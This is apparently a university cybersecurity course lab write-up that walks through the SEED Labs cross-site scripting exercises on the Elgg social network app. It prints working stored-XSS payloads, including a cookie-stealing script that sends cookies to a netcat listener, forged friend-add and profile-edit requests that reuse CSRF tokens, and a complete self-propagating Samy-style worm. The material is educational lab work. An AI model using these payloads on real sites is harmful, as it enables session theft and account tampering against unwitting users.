# Cross-Site Scripting (XSS)
In this lab we will show how to exploit Cross-site Scripting in [Elgg](https://elgg.org/), a popular open-source web app for social networks.

Requirements for the activity can be found in the [lab PDF](06_XSS_LAB.pdf).

## Tools
- Seed Labs project [Cross-Site Scripting Attack Lab (Elgg)](https://seedsecuritylabs.org/Labs_20.04/Web/Web_XSS_Elgg/)
- Burp Suite [Community Edition](https://portswigger.net/burp/communitydownload)

# Setup
To execute the web app a machine with Fedora 44 and Docker was used. You can also use the [pre-built SEED VM](https://seedsecuritylabs.org/labsetup.html).

## Hostname mapping
To do the activity we mapped as suggested the app's container IP to the hostname `www.seed-server.com`, this allows us to access the application from browser at [http://www.seed-server.com](http://www.seed-server.com). The other names (i.e. `www.exampleXYZ.com`) are not needed as they are used in task 7 which we will not execute.
1) Edit `/etc/hosts` file, using a text editor (e.g. `nano`) and add the following entry:
```sh
[...]
10.9.0.5    www.seed-server.com
```
3) Save and restart DNS service:
```sh
sudo systemctl restart systemd-resolved
```

## App setup
To start the app we will use Docker: in the [`Labsetup.zip`](SEED%20Labs/Labsetup.zip) archive there is a preconfigured compose file that allows us to build the image and start the containers. 
1) Extract `Labsetup.zip` in the `Labsetup` folder and enter it
2) Build the image using compose:
```sh
docker compose build
```
3) Start the container:
```sh
docker compose up -d
```

You can then manage the stack using usual Docker commands:
```sh
docker compose up -d # Start the containers in detached mode
docker compose down  # Stop the containers
docker ps  # Show running containers (with their IDs)
docker exec -it <ID> /bin/bash  # Start and "connect" to container's bash
```

# Tasks
The tasks for this activity are described in the attached [PDF](SEED%20Labs/Web_XSS_Elgg.pdf).
## Task 1
In the first task we want to embed in our profile a JavaScript program which will be executed when someone visits our profile page. 
After logging in as one of the users (we know all the passwords, they are reported in the  [PDF](SEED%20Labs/Web_XSS_Elgg.pdf)), we can go to our [profile page](http://www.seed-server.com/profile/) and press `Edit profile`. A form will appear, and we can set the `Brief description` field to be our malicious script:
```js
<script>alert('XSS');</script>
```

After saving we will be redirected to the profile page and alert pop-up will appear: the script has been executed automatically!

![](attachments/Pasted%20image%2020261112115914.png)

The same happens if another user visits our profile (you can try it logging in as another user). 

>We tried doing the same in the `About me` section, but it didn't work. We will address this in [task 4](#Task%204).

## Task 2
This task's objective is to edit the previous script to make it display the user's cookies.
Go to `Edit profile` as before and set `Brief description` to:
```js
<script>alert(document.cookie);</script>
```

Save, then wait for the redirect: the alert shows up and this time it contains your cookies!

![](attachments/Pasted%20image%2020261112122344.png)

If you visit the profile from another user's session, the pop-up will always show the logged in user's cookies, this is because only the user themselves can see their cookies.

## Task 3
In a real scenario the attacker wants to steal user's cookies, in this task we will address this.

The first thing to do is setting up an endpoint where the attacker will receive the cookies. To do so we can use `netcat`, a program that can launch a TCP server that listens on the machine (we will not cover the installation here, it depends on your OS). We launch it on port `5555` from the terminal with the command:
```sh
nc -lknv 5555
```
It will start, and basically it will print out whatever request is sent to it.

Now we need to edit the JS script to send the cookies to this server. Proceeding as before we can set the `Brief description` to:
```js
<script>document.write('<img src=http://localhost:5555?c=' + escape(document.cookie) + '>');</script>
```

Now, every time you or any user visit that profile the script will try to load the image, sending to the `netcat` server a `GET` request with the cookies as parameter, as shown in the screenshot. 
![](attachments/Pasted%20image%2020261112145254.png)

> We had to substitute `10.9.0.1` with `localhost` in the script because `netcat` is running directly on the machine, and also the browser we are using, so the request comes from the machine itself and has to go to the machine itself. 

## Task 4
In this task we want to create a script that automatically adds Samy as a friend of the user that visits his profile. 

The first thing to do is investigating how the `Add friend` functionality works. While using Burp proxy, and looking at the HTTP history we can observe the following request when clicking on the button:
```http
GET /action/friends/add?friend=59&__elgg_ts=1794494087&__elgg_token=_4Mkes7JkDFXRLWIKUTjrg&__elgg_ts=1794494087&__elgg_token=_4Mkes7JkDFXRLWIKUTjrg HTTP/1.1
```
Trying with different profiles, we see that the parameter `friend` is like the ID of a user. In fact `59` is Samy's ID. 

With this information we can complete the given JS skeleton as follows:
```js
<script type="text/javascript">
	window.onload = function () {
		var Ajax=null;
		var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
		var token="&__elgg_token="+elgg.security.token.__elgg_token;
		
		//Construct the HTTP request to add Samy as a friend.
		var sendurl='/action/friends/add?friend=59' + ts + token;
		
		//Create and send Ajax request to add friend
		Ajax=new XMLHttpRequest();
		Ajax.open("GET", sendurl, true);
		Ajax.send();
	}
</script>
```
This script must be put in the `About me` section of Samy's profile page (login with his profile and go to profile editing). Make sure to use the Text editing mode of the field, you can enable it clicking on `Edit HTML`, because it inserts the text (and so the HTML code) as it is without extra code.

Now when a user visits Samy's profile page, Samy is automatically added as friend, you can see it in the proxy request history but also looking in the `Friends` page from the menu.

### Questions
1) Explain the purpose of the following lines, why are they needed?
```js
...
var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
var token="&__elgg_token="+elgg.security.token.__elgg_token;
...
```
- These two lines allow the script to extract the anti CSRF tokens. They are needed because `Elgg` implements these tokens as CSRF defense, if no tokens are sent or they are wrong, the request is marked as non authorized and the attack wouldn't succeed.

2) If the `Elgg` application only provide the Editor mode for the `About Me` field, i.e.,
you cannot switch to the Text mode, can you still launch a successful attack?
- No, you can't because this mode neutralizes special characters, using different encoding, so the browser interprets them simply as text rather than HTML tags. 
For example the following lines:
```js
<script type="text/javascript">
	window.onload = function () {
		var Ajax=null;
		...
	}
</script>
```
becomes:
```text
&lt;script type="text/javascript"&gt;<br />
&nbsp;&nbsp; &nbsp;window.onload = function () {<br />
&nbsp;&nbsp; &nbsp;&nbsp;&nbsp; &nbsp;var Ajax=null;<br />
...
&nbsp;&nbsp; &nbsp;}<br />
&lt;/script&gt;
```

## Task 5
This task asks to improve the previous script, with the scope of modifying the profile of the user that visits Samy's page. Let's explore the profile editing feature looking at the proxied HTTP requests.

Modifying the `About me` field in Text mode, we observe the following request (we omitted the not useful parts):
```http
POST /action/profile/edit HTTP/1.1
Host: www.seed-server.com
[...]
Content-Type: multipart/form-data; 
boundary=----WebKitFormBoundaryJLFTJ9hhCg08I3Jn
[...]
Cookie: Elgg=gku3fibk5dc413ukhct1cp4cen
Connection: keep-alive

------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="__elgg_token"

wAgmn5iOtDCXLXeK1zG9yw
------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="__elgg_ts"

1794581642
------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="name"

Alice
------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="description"

Hi! I'm Alice
------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="accesslevel[description]"

[...]

------WebKitFormBoundaryJLFTJ9hhCg08I3Jn
Content-Disposition: form-data; name="guid"

56
------WebKitFormBoundaryJLFTJ9hhCg08I3Jn--
```
To understand what we are looking at, we observe that `Content-Type` is set to `multipart/form-data`: we can learn how it works on [MDN Web Docs](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Methods/POST#multipart_form_submission). In practice there is a delimiter string that separates the `Content-Disposition` headers, each of which contains information about how the form data should be processed, and the actual field content.

Playing a bit using Burp Repeater, we understand that:
- CSRF tokens are required to complete successfully the request
- The last field is `guid` (hidden in the visual page), which must coincide with the logged in user to complete the profile editing successfully
- We can send only the fields that we want to change, the others will remain unvaried

Now we are ready to prepare the attack. In the provided skeleton we see that the `Content-Type` header is set to the more classical `application/x-www-form-urlencoded` that is simpler to construct (the same used in previous task, to learn more see [MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Methods/POST#url-encoded_form_submission)). So the program becomes:
```js
<script type="text/javascript">
window.onload = function(){
	//JavaScript code to access user name, user guid, Time Stamp __elgg_ts
	//and Security Token __elgg_token
	//The username is actually not required
	// var userName="&name="+elgg.session.user.name;
	var guid="&guid="+elgg.session.user.guid;
	var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
	var token="&__elgg_token="+elgg.security.token.__elgg_token;
	//Construct the content of your url.
	var content="description=HACKED" + ts + token + guid;
	var samyGuid=59;
	var sendurl="/action/profile/edit";
	if(elgg.session.user.guid!=samyGuid)
	{
		//Create and send Ajax request to modify profile
		var Ajax=null;
		Ajax=new XMLHttpRequest();
		Ajax.open("POST", sendurl, true);
		Ajax.setRequestHeader("Content-Type",
							  "application/x-www-form-urlencoded");
		Ajax.send(content);
	}
}
</script>
```
The script edits the `About me` section of the user putting the text "HACKED" in it. 

We put it in the Samy's profile as before, and then after logging in with another user we can visit his profile, then coming back to the user's profile it should be changed, as shown in the animated screenshots.
![](attachments/task5_animated.gif)

### Questions
3) Why do we need the following line?
```js
...
if(elgg.session.user.guid!=samyGuid)
...
```
- This line is important, because it excludes Samy from being hacked himself. If we remove it, after reloading the profile page we will see the text "HACKED" in the description. At this point, the malicious code is not there anymore, so no more attacks to other users.

## Task 6
In the last task we want the malicious program to become a worm that self propagates. In particular the script must add the user Samy as a friend, and also copy itself in the victim's profile. We will use the **DOM Approach** described in the [PDF](SEED%20Labs/Web_XSS_Elgg.pdf).

To start we can use the given code, reported here for simplicity:
```js
<script id="worm">
	var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
	var jsCode = document.getElementById("worm").innerHTML;
	var tailTag = "</" + "script>";
	var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);
	alert(jsCode);
</script>
```
What we expect is that when we visit Samy's profile we see an alert with a copy of the inner tags code. It works:
![](attachments/Pasted%20image%2020261113172948.png)

At this point we have to put together all what we learned and wrote before. The script we created and put in Samy's description is this:
```js
<script id="worm" type="text/javascript">
window.onload = function(){
	var guid="&guid="+elgg.session.user.guid;
	var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
	var token="&__elgg_token="+elgg.security.token.__elgg_token;
	
	// Construct the URL to add Samy as a friend
	var friendUrl='/action/friends/add?friend=59' + ts + token;
	
	// Construct the worm
	var samyGuid=59;
	var editUrl="/action/profile/edit";
	
	var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
	var jsCode = document.getElementById("worm").innerHTML;
	var tailTag = "</" + "script>";
	var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);
	
	var content= "description=" + wormCode + ts + token + guid;
	
	// Take action only if the logged in user is not Samy
	if(elgg.session.user.guid!=samyGuid)
	{
		// Send the request to add Samy as a friend
		var Ajax=null;
		Ajax=new XMLHttpRequest();
		Ajax.open("GET", friendUrl, true);
		Ajax.send();
		
		// Send the request to edit the profile page
		// (worm propagation)
		Ajax=null;
		Ajax=new XMLHttpRequest();
		Ajax.open("POST", editUrl, true);
		Ajax.setRequestHeader("Content-Type",
							  "application/x-www-form-urlencoded");
		Ajax.send(content);
	}
}
</script>
```

At this point we can try to visit the Samy's profile using another user account: as we expected we automatically become his friend, and then going to our profile editing we can see that the same JS code was added in the description. Changing again the account, this time we can open both the previous user's profile or the Samy's one, the code is executed in any of them, and propagated to this account. The attack is done and the _Samy Worm_ clone works successfully.

---
[Emanuele Pines](https://mnlpns.it) - Cybersecurity Lab Course - A.Y. 2026/2027 - University Of Trieste